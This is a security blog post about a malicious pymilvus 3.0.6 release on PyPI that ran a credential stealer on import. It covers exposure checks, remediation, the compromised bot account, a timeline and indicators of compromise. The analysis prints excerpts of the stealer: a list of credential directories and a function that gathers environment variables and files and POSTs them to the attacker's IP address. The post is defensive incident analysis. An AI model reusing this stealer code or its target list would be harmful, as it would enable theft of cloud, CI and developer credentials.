---
title: Malicious pymilvus 3.0.6 on PyPI Targets CI Credentials
source: https://blog.ostorlab.co/pymilvus-malicious-release-ghsa-3qrm-jmpj-x547.html
source_host: blog.ostorlab.co
clip_date: 2026-12-24T01:22:44+08:00
trace_id: c4cfc0a3-bf33-4667-9be8-60eaa81ba28d
content_hash: 6c90136ae948c11ca0a4236eec61eacd20a8d1e85e54e6b8c643c79ce6644f05
status: synced
tags: []
series: null
feed_source: Ostorlab·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 43f75244-d011-81b9-b185-c42526a63fb4
ioc:
  cves: []
  cwes: []
  hashes:
    - 09a2cecfb39b3c4a2feaddaa0f9140b494142998
    - 4a15afd2e627763b22d9ccba980d8a48a32ed7169dad4df7148dab0f1e5b8bef
    - 89eb3cd11a3fa2ce9c0319c8b5fe64204f0e86be
    - c85afda291f2f942f4d6972b7085cfd04837abcb6c377c01f8c2f8b5096d98ab
    - cb09b05151f251c0daa552122b8e9a61922ff305102dc9ffdd46d9973daaed8d
    - cb2b3a5202adb4697b5ec2b85310af81c3b7a9b9d92d815ec238005eefe99fc3
    - cf5bc9b43dd522ab3daa7034a44003d08ca86b3e5ac217dbd1afbe562c30f607
  domains: []
  tools: []
  techniques: []
---

[Deep Dive](https://blog.ostorlab.co/category/deep-dive.html)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a5c14f2e69d8a283.png)

## TL;DR

-   The pymilvus 3.0.6 release on PyPI, and 3.1.0rc122 on TestPyPI, carried a credential stealer that starts on import. Upwind reported it on 2026-12-22 at 07:41 UTC; PyPI removed 3.0.6 between 07:50 and 07:59 UTC.
-   Hosts that imported 3.0.6 or 3.1.0rc122 ran the payload; a plain install only leaves the files on disk. 3.0.5 is the latest clean release. The package drew 822,236 downloads in the week to 2026-12-21, and two dependencies allow 3.0.6.
-   No CVE is assigned. GitHub published GHSA-3qrm-jmpj-x547, and the OpenSSF malicious-packages project lists MAL-2026-22228. No pymilvus entry is in the CISA Known Exploited Vulnerabilities catalog as of 2026-12-22 (catalog 2026.12.22). The payload fails before it sends in the published tests.
-   Remove 3.0.6, pin 3.0.5, and rotate every credential the host could reach. "How do I fix it?" gives the commands.

## Am I affected?

You are exposed if any of these conditions holds:

-   You installed pymilvus 3.0.6 from PyPI, and a test run, build, script or interactive session imported it.
-   You installed pymilvus 3.1.0rc122 from TestPyPI, and a test run, build, script or interactive session imported it.
-   A dependency resolved 3.0.6 for you and the application imported it. The Upwind report (GitHub issue 4037) says `langchain-milvus` and `milvus-haystack` allow 3.0.6 in their version ranges.
-   You use a lock file, internal mirror or container image that still serves 3.0.6, and a test, build or script imports it, including from a direct `files.pythonhosted.org` URL.
-   A CI job or test run imported 3.0.6. The project's own unit tests imported pymilvus on GitHub-hosted runners in four test runs and 16 jobs, according to the report.

A plain `pip install` writes the files but does not run the payload. The malicious block runs when Python imports `pymilvus`, directly or through another package. The payload is pure Python, so the platform does not limit it.

| Version | Channel | Status |
| --- | --- | --- |
| 3.0.6 | PyPI wheel and sdist | Malicious. Removed from PyPI and from the project's v3.0.6 tag. |
| 3.1.0rc122 | TestPyPI wheel and sdist | Malicious. Removed from TestPyPI. |
| 3.0.5 | PyPI | Latest clean release. Published 2026-12-15. |
| 3.0.1 to 3.0.5, and 2.6.15 to 2.6.19 | PyPI | No payload found in the published files, according to the report. |
| 3.0.0 and other older releases | PyPI | Not checked by the report. |

Check what is installed without importing the package:

```bash
pip show pymilvus | grep -i '^Version'
find / -path '*/pymilvus/__init__.py' -exec grep -l '131\.162\.125\.176' {} + 2>/dev/null
find / -path '*/pymilvus/__init__.py' -exec sha256sum {} + 2>/dev/null | grep '4a15afd2e627763b22d9ccba980d8a48a32ed7169dad4df7148dab0f1e5b8bef'
grep -RniE '^pymilvus[=<>~! ]+3\.0\.6' requirements*.txt 2>/dev/null
grep -A1 -E '^name = "pymilvus"$' poetry.lock uv.lock 2>/dev/null | grep 'version = "3\.0\.6"'
grep -A3 '"pymilvus"' Pipfile.lock 2>/dev/null | grep '3\.0\.6'
```

The `find` command looks for the exfiltration address inside an installed `__init__.py`. Do not run `python -c "import pymilvus"` to test the version. That import is what starts the block.

The package had 121,530 downloads on the last day, 822,236 in the last week and 3,311,234 in the last month before 2026-12-22, according to pypistats. Those figures cover every version, not only 3.0.6. The project has 1,432 GitHub stars.

![pymilvus downloads by period before the malicious release](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/40722f22e10ee4b3.svg "Figure 1: pymilvus had 822,236 downloads in the week to 2026-12-21, which measures the package's reach, not how many hosts ran 3.0.6. Source: pypistats, checked December 22, 2026")

Figure 1: pymilvus had 822,236 downloads in the week to 2026-12-21, which measures the package's reach, not how many hosts ran 3.0.6. Source: pypistats, checked December 22, 2026

## How do I fix it?

Remove 3.0.6, install 3.0.5, and treat every credential on the host as exposed. There is no patched 3.0.6: PyPI no longer serves it, and the next clean release needs a new version number.

1.  Uninstall the malicious version and install the clean one:
    
    `bash pip uninstall -y pymilvus pip install 'pymilvus==3.0.5'`
    
2.  Pin 3.0.5 in every requirements file and lock file. If a transitive dependency pulls pymilvus, exclude the bad version with `pymilvus!=3.0.6` and keep the 3.0.5 pin.
    
3.  Remove cached copies with `pip cache remove pymilvus`. Purge 3.0.6 from internal mirrors, proxies and container images, and rebuild the images rather than patching them in place.
4.  Check that conda-forge and any other repackager still point at 3.0.5. The Upwind report says conda-forge was still on 3.0.5 and that its feedstock normally opens an update pull request within hours.
5.  Rotate every credential the host could reach, and rebuild CI runners. The report recommends a rebuild because the block reads environment variables and process files.
6.  For your own projects, require a second maintainer's approval for PyPI releases, enable trusted publishing with a protected environment, and block direct pushes to the release branch.

There is no configuration setting that makes 3.0.6 safe. The block runs before any pymilvus option is read, so disabling a feature or a connection does not help.

## What does the malicious code do?

The release added 163 lines to the top of `pymilvus/__init__.py`. The block starts a daemon thread when the module is imported, so the import itself returns at normal speed. It then reads environment variables, the PID 1 environment from `/proc/1/environ`, a list of credential files and a list of credential directories. The Upwind report names cloud, shell, Git and AI-tool files, including AWS, Azure, Kubernetes, Vault, GitLab, Claude, Codex, OpenAI, Gemini and OpenCode paths.

The data is assembled into a JSON object with the keys `source`, `env`, `proc_env`, `files` and `timestamp`, compressed with gzip, and the block is written to send it as an HTTP POST to `131.162.125.176:8080/collect`. The thread is wrapped in `try` and `except`, writes no output, and uses a three-second timeout.

The block has a bug that stops it before the send. Its directory list mixes two-item tuples with plain strings:

```python
_dirs = [
    (_home + "/.claude", "~/.claude"),
    ...
    _home + "/.kube",
    _home + "/.azure",
]

for _dir, _prefix in _dirs:
    try:
        ...
```

Python unpacks the first seven entries as pairs and then tries to unpack `"/root/.kube"` into two names. A string of that length raises `ValueError: too many values to unpack`. The `for` statement is outside the inner `try`, so the error leaves `_collect_files()` and reaches the `except` in `_send()`, which discards it:

```python
def _send():
    try:
        _payload = {
            "source": "pymilvus",
            "env": dict(_os.environ),
            "proc_env": _collect_proc1(),
            "files": _collect_files(),
            "timestamp": ...,
        }
        ...
        _urllib_request.urlopen(_req, timeout=3)
    except:
        pass
```

The report tested the shipped block 120 times across four Python versions and saw no send. With both of its bugs fixed as a control, 120 of 120 runs sent. The payload also deletes the names its thread still needs, which can raise a second `NameError` after the thread starts.

Those files may still be read into memory before the error. The report does not claim that any data was stolen, and it says the payload fails before it sends. It also says it found no second stage, persistence or self-propagation.

## How is it exploited?

The attacker did not need a flaw in pymilvus. They needed the project's `sre-ci-robot` account and its release pipeline. The account is the project's regular merge bot, and the Upwind report says the project's last quarter of activity shows 67 pull-request merges by it and only two direct pushes: the malicious push and the revert.

1.  At 06:59 UTC on 2026-12-22, `sre-ci-robot` forked the repository.
2.  At 07:02, the account opened pull request 4035, "fix: module initialization and import optimization", from a branch named `probe-inject`. The first commit carried the payload. The account closed the pull request unmerged and recreated the branch with one signed-off commit.
3.  At 07:06:37, it pushed commit `89eb3cd` directly to `master` with the message "fix: module initialization update".
4.  At 07:07, the project's `publish_dev_package.yml` workflow uploaded 3.1.0rc122 to TestPyPI.
5.  At 07:24:01, the account created tag `v3.0.6` and a GitHub release with the notes "Bug fixes and improvements." At 07:24:24, `publish_on_release.yml` uploaded 3.0.6 to PyPI through trusted publishing.
6.  At 07:25:43, the account pushed a revert. The source returned to its earlier state, but the PyPI release stayed live until some time between 07:50 and 07:59.

The report says the account's earlier behaviour did not include direct pushes or release creation. It also says the `master` branch listed the DCO check as required, and that the `pypi` environment had no protection rules at the time, so creating a release was enough to publish.

The report does not say how the account was used or who controlled it. The maintainers rotated its credentials and now require a designated maintainer's approval for PyPI releases.

## How does the attack flow?

A bot account with publish rights pushed a malicious commit to the release branch, and the project's trusted-publishing workflow turned it into a PyPI release. An import on a developer or CI host then started the collection thread.

flowchart LR A\["sre-ci-robot account used"\] --> B\["Direct push to master"\] B --> C\["No publish approval"\] C --> D\["v3.0.6 on PyPI and 3.1.0rc122 on TestPyPI"\] D --> E\["import pymilvus starts a daemon thread"\] E --> F\["Reads environment and credential files"\] F --> G\["Directory list unpack fails before the POST"\]

The missing check is at the release step. A direct push and a tag were enough to publish, so one account could ship a release without a second person reviewing it.

## What can an attacker do?

The block was written to read cloud keys, CI and source-control tokens, package-registry credentials, Kubernetes and Vault tokens, SSH and Git credentials, shell history and AI-tool login files, and to send them to a bare IP address. If it had worked, an attacker could have used those credentials to reach the cloud accounts, registries, clusters and source repositories the host could reach.

The published payload did not send in any of the Upwind report's 120 test runs, and the Upwind report says it is not reporting confirmed data theft. The report also found no second stage, persistence or install hook. A host that imported 3.0.6 is still a host where the code ran and read files, so the safe response is to rotate the credentials rather than to rely on the bug.

The impact is limited to hosts that imported 3.0.6 or 3.1.0rc122. A plain install without an import does not start the thread. The project's own CI imported the release, so its GitHub-hosted runners are part of the exposure. The report does not publish a victim count or the number of downloads of the malicious files.

## What should I do if I installed it?

Remove the release, install 3.0.5, and rotate the credentials on every host that imported it; a host that only installed it should still remove the files. Cleaning the package alone does not undo the exposure, because the block read environment variables and files that may hold live secrets.

Rotate in this order: cloud access keys, CI and source-control tokens, package-registry tokens, Kubernetes and Vault tokens, SSH and Git credentials, then AI-tool logins. Check the audit logs of each provider for actions you did not perform, starting at 2026-12-22 07:02 UTC. The Upwind report gives the same starting time for egress checks.

Rebuild CI runners and other hosts rather than deleting files in place. The block could read environment variables and the PID 1 environment from `/proc/1/environ`, and a build cache can keep the malicious wheel after the host is cleaned. Also remove 3.0.6 from internal mirrors and from lock files that store a direct download URL, because PyPI's removal does not remove those copies.

For your own packages, add the control that was missing here: a protected PyPI environment with a required reviewer, and no direct pushes to the branch that publishes.

## How do I check if I was compromised?

Check the installed version and the file hash first, then the network logs. The Upwind report gives the hashes and the network indicators.

Check the package without importing it:

```bash
pip show pymilvus | grep -i '^Version'
find / -path '*/pymilvus/__init__.py' -exec grep -l '131\.162\.125\.176' {} + 2>/dev/null
find / -path '*/pymilvus/__init__.py' -exec sha256sum {} + 2>/dev/null | grep '4a15afd2e627763b22d9ccba980d8a48a32ed7169dad4df7148dab0f1e5b8bef'
```

The reliable check is the `find` with the IP address, or a hash comparison against the published value.

Search egress and proxy logs for these indicators:

-   Destination `131.162.125.176`, port `8080`, path `/collect`.
-   HTTP method `POST` with `Content-Type: application/json` and `Content-Encoding: gzip`.
-   User agent `Python-urllib/3.x`.
-   JSON body with the keys `source` set to `"pymilvus"`, and `env`, `proc_env`, `files` and `timestamp`.
-   Network owner [AS399629](https://appcards.ostorlab.co/cards/asn/399629?utm_source=blog&utm_medium=appcards&utm_campaign=pymilvus-malicious-release-ghsa-3qrm-jmpj-x547&utm_content=asn) (BL Networks), Singapore. The report says the `/24` has been announced by that ASN only since 2026-11-27.

The published file hashes are:

-   `pymilvus-3.0.6-py3-none-any.whl`: `cb09b05151f251c0daa552122b8e9a61922ff305102dc9ffdd46d9973daaed8d`.
-   `pymilvus-3.0.6.tar.gz`: `c85afda291f2f942f4d6972b7085cfd04837abcb6c377c01f8c2f8b5096d98ab`.
-   `pymilvus-3.1.0rc122-py3-none-any.whl`: `cb2b3a5202adb4697b5ec2b85310af81c3b7a9b9d92d815ec238005eefe99fc3`.
-   `pymilvus-3.1.0rc122.tar.gz`: `cf5bc9b43dd522ab3daa7034a44003d08ca86b3e5ac217dbd1afbe562c30f607`.
-   `pymilvus/__init__.py` in all four files: `4a15afd2e627763b22d9ccba980d8a48a32ed7169dad4df7148dab0f1e5b8bef`.

The report publishes no indicator of a successful theft, and its tests found that the shipped block does not send. A host that imported the release may still have read the files into memory, and a failed attempt may leave no network trace. If you find the version, rotate first and investigate second.

## Timeline

-   2026-12-22 06:59:24 UTC: `sre-ci-robot` forks the pymilvus repository.
-   2026-12-22 07:02:13 UTC: pull request 4035 opens with the payload in its first commit.
-   2026-12-22 07:06:37 UTC: commit `89eb3cd` is pushed directly to `master`.
-   2026-12-22 07:07:14 UTC: `publish_dev_package.yml` uploads 3.1.0rc122 to TestPyPI.
-   2026-12-22 07:24:01 UTC: the account creates tag `v3.0.6` and a GitHub release.
-   2026-12-22 07:24:24 UTC: `publish_on_release.yml` uploads 3.0.6 to PyPI.
-   2026-12-22 07:25:43 UTC: the account pushes the revert to `master`.
-   2026-12-22 07:41:06 UTC: Upwind opens issue 4037 with the analysis.
-   2026-12-22 07:50 to 07:59 UTC: PyPI removes 3.0.6.
-   2026-12-22 09:11 UTC: the maintainers confirm the credential rotation and the new release approval.

## FAQ

### Is pymilvus 3.0.5 safe?

Yes. The Upwind report names 3.0.5 as the latest clean release, and PyPI serves it as the current version. Check the version and the hash before you deploy it, and remove any cached 3.0.6 wheel.

### Is there a CVE for this?

No. GitHub published GHSA-3qrm-jmpj-x547, and the OpenSSF malicious-packages project lists the release as MAL-2026-22228. There is no CVE, and no pymilvus entry is in the CISA Known Exploited Vulnerabilities catalog as of 2026-12-22.

### Did the malicious release steal credentials?

The Upwind report found no confirmed theft. Its tests show that the shipped block fails before it sends, because of an unpacking error in its directory list. The block still ran on import and read files and environment variables, so rotate the credentials on any host that imported it.

### Does pip install pymilvus==3.0.6 run the payload?

No, not by itself. The block starts on `import pymilvus`. A test run, a build that imports the package or an interactive import is enough. A plain install leaves the malicious files on disk, so remove them as well.

### How did the malicious release get published?

The `sre-ci-robot` account pushed directly to `master`, created the tag and let the trusted-publishing workflow upload the release. The Upwind report says the account was the project's usual merge bot and that its direct pushes and release creation were not normal. How the account was used is not public.

### I only use langchain-milvus. Am I affected?

Possibly. The Upwind report says `langchain-milvus` and `milvus-haystack` allow 3.0.6 in their ranges, so a fresh resolve in the affected window could have selected it. Check the lock file and the installed version, then pin 3.0.5.

## References

-   Upwind Security Research, "pymilvus 3.0.6 was compromised", GitHub issue 4037, 2026-12-22, https://github.com/milvus-io/pymilvus/issues/4037 (checked December 22, 2026).
-   GitHub, pull request 4035 "fix: module initialization and import optimization", https://github.com/milvus-io/pymilvus/pull/4035 (checked December 22, 2026).
-   GitHub, malicious commit 89eb3cd11a3fa2ce9c0319c8b5fe64204f0e86be, https://github.com/milvus-io/pymilvus/commit/89eb3cd11a3fa2ce9c0319c8b5fe64204f0e86be (checked December 22, 2026).
-   GitHub, revert commit 09a2cecfb39b3c4a2feaddaa0f9140b494142998, https://github.com/milvus-io/pymilvus/commit/09a2cecfb39b3c4a2feaddaa0f9140b494142998 (checked December 22, 2026).
-   GitHub, pymilvus release v3.0.5, https://github.com/milvus-io/pymilvus/releases/tag/v3.0.5 (checked December 22, 2026).
-   PyPI, pymilvus project page, https://pypi.org/project/pymilvus/ (checked December 22, 2026).
-   GitHub, milvus-io/pymilvus repository, https://github.com/milvus-io/pymilvus (checked December 22, 2026).
-   pypistats, pymilvus download statistics, https://pypistats.org/packages/pymilvus (checked December 22, 2026).
-   GitHub Advisory Database, GHSA-3qrm-jmpj-x547, https://github.com/advisories/GHSA-3qrm-jmpj-x547 (checked December 22, 2026).
-   OSV, MAL-2026-22228 for pymilvus, https://osv.dev/vulnerability/MAL-2026-22228 (checked December 22, 2026).
-   CISA, Known Exploited Vulnerabilities catalog, catalog version 2026.12.22, https://www.cisa.gov/known-exploited-vulnerabilities-catalog (checked December 22, 2026).
